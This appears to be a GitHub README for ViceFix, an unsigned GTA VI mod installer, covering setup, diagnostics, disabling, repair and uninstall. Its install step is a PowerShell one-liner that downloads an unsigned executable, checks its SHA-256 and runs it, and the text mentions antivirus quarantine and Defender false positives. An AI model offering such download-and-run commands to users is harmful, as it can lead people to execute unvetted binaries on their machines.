# ViceFix 4.0.0 Beta 3 for Windows x64 (GUI Installer & Hub)

This is an unsigned, 100% offline Story Mode preview for GTA VI `1.0.2.1`. It ships as a single-file desktop **GUI installer & manager (`ViceFixSetup.exe`)** with the ViceFix engine and official **VISE 1.3.0** compiled directly inside — zero console prompts, zero separate downloads, and zero developer tools required.

Supports **LMB v0.9 Moonshot Native (`<root>\larp.exe`)**, **LMB v0.8 Hosted (`<root>\bin\larp.exe`)**, **Vodka Continued**, **Tequila**, **VIctory / ReVIctory**, **CNF 2.0**, **Darner**, **Clancy**, and **WingVIn**. The 3D phone uses the Microsoft Edge WebView2 Runtime (pre-installed on Windows 10/11).

## Install (Opens the GUI Immediately)

1. Start unmodified GTA VI once, finish first-run screens to Story Mode, then close the game and your launcher.
2. Paste the single line below into **PowerShell** (or download [ViceFixSetup.exe](https://github.com/AC-Tech-Pro/ViceFix/releases/download/beta-4.0.0-3/ViceFixSetup.exe) directly from the [GitHub prerelease](https://github.com/AC-Tech-Pro/ViceFix/releases/tag/beta-4.0.0-3) and double-click it). The command downloads the installer, verifies its SHA-256, and **immediately opens the ViceFix GUI installer** — nothing else runs in the terminal.

```powershell
$f="$env:LOCALAPPDATA\ViceFixSetup.exe"; curl.exe -fL "https://github.com/AC-Tech-Pro/ViceFix/releases/download/beta-4.0.0-3/ViceFixSetup.exe" -o $f; if ($LASTEXITCODE -eq 0 -and (Get-FileHash -LiteralPath $f).Hash -eq '5837E6A94B617D99DF3960869D60C6B67FB9E38A6EBCF2FB4F308020066483FE') { Start-Process -FilePath $f } else { throw 'ViceFix download or checksum failed' }
```

The installer SHA-256 is `5837E6A94B617D99DF3960869D60C6B67FB9E38A6EBCF2FB4F308020066483FE`.

3. Inside the **ViceFix Hub** GUI window:
   - Check that your PC runner (`LMB · Moonshot Native`, `LMB`, `Vodka Continued`, `VIctory`, etc.) and GTA VI `Game\` folder are detected. If your runner lives in a custom folder, click **Browse Runner Folder...** and pick the folder containing `larp-launcher.exe`, `larp.exe`, `vodka.exe`, `cnf.exe`, or `victory.exe`.
   - Click **Install ViceFix (Recommended)** for 1-click setup, or **Start 5-Step Custom Setup** to customize modules, graphics preset, controls, and language.
4. Once setup finishes, click **Launch GTA VI Now** right inside the Hub (so you launch the exact runner ViceFix installed into). Look for **Pause → Mods**, the **Ocean Beach Casino** pier (walk in from the beach), the **Sunshine** 3D phone app, and **F6** First-Person.

## Check Game Status (Live Built-In Diagnostics)

If you want to verify GTA VI loaded ViceFix — or troubleshoot why a runner didn't load mods:

1. Open **ViceFix Hub** → **Overview & Ports** → click **Check Game Status** on your runner row.
2. It verifies live whether `xinput1_4.dll` / `vise_core.dll` / `mod_manager_bridge.asi` are intact (catching antivirus quarantine immediately), whether LMB `Clean Session` / `xinput1_4.dll.off` is blocking mods, and whether `vise.log` confirmed `VISE 1.3.0` + `ModManagerBridge` loaded on your last launch.
3. Click **Copy Diagnostic Report** to copy a 10-line sanitized report (usernames automatically redacted) if you need help.

## Disable / Re-Enable ViceFix (Pure Vanilla Mode)

Want to play unmodified vanilla GTA VI without uninstalling?

1. Close GTA VI and your launcher.
2. Reopen **ViceFix Hub** (`%LOCALAPPDATA%\ViceFix\ViceFixHub.exe` or `%LOCALAPPDATA%\ViceFixSetup.exe`).
3. On your runner row in **Overview & Ports**, click **Disable ViceFix**.
4. Start the game normally — it now boots pure vanilla GTA VI while keeping all your ViceFix settings, modules, and story saves intact.
5. Anytime later, close the game and click **Enable ViceFix** to turn ViceFix right back on.

## Verify, Repair, or Clean Uninstall

- **Verify / Repair:** After a runner update, open ViceFix Hub and click **Verify / Repair** on your port row. It restores any missing or overwritten files without overwriting in-game `settings.ini` edits.
- **100% Save-Safe Clean Uninstall:** Open ViceFix Hub → **Clean Uninstall** (or Windows **Settings → Apps → Installed Apps → ViceFix**). Uninstall removes every file ViceFix created (even if ViceFix is currently paused/disabled), restores every pre-existing config (`settings.ini`, `vise.ini`, `lmb.toml`) byte-for-byte from backup, and **never touches or deletes your GTA VI story saves**.

## What Fixed Beta 1/2 "Nothing Changed" in Beta 3

- **LMB v0.9.0 / v0.9.1 ("Moonshot") Root Runtime Fix:** LMB v0.9 puts the converted native `larp.exe` in `<root>\larp.exe` (not `<root>\bin\larp.exe`) while still keeping a `bin\` folder. Beta 1 and Beta 2 mistakenly installed into `<root>\bin\`, so `<root>\larp.exe` never loaded `xinput1_4.dll`. Beta 3 gives `<root>\larp.exe` precedence, automatically cleans any stale Beta 1/2 files from `<root>\bin\`, and installs directly beside the real running executable.
- **Upgraded Bundled VISE `1.2.0` → Official `VISE 1.3.0`:** Adds D3D12 Agility SDK delay-loading (required on LMB v0.9 Moonshot), Win32 `VS_VERSION_INFO` across all VISE DLLs/ASIs (reduces Windows Defender false positives), cooperative detour chaining, VODKA-RDNA loading fix, and CNF 2.0 / Tequila / Darner / WingVIn / Clancy support.
- **VODKA & Tequila Auto-Discovery + LMB Blocker Clearing:** Reads `%APPDATA%\app.skuza.vodka\launcher-config.json` & `app.tequila.launcher\launcher-config.json` automatically, clears paused `xinput1_4.dll.off` (backed up for uninstall), and flags LMB `Clean Session` (`LARP_NO_MODS`) in diagnostics.
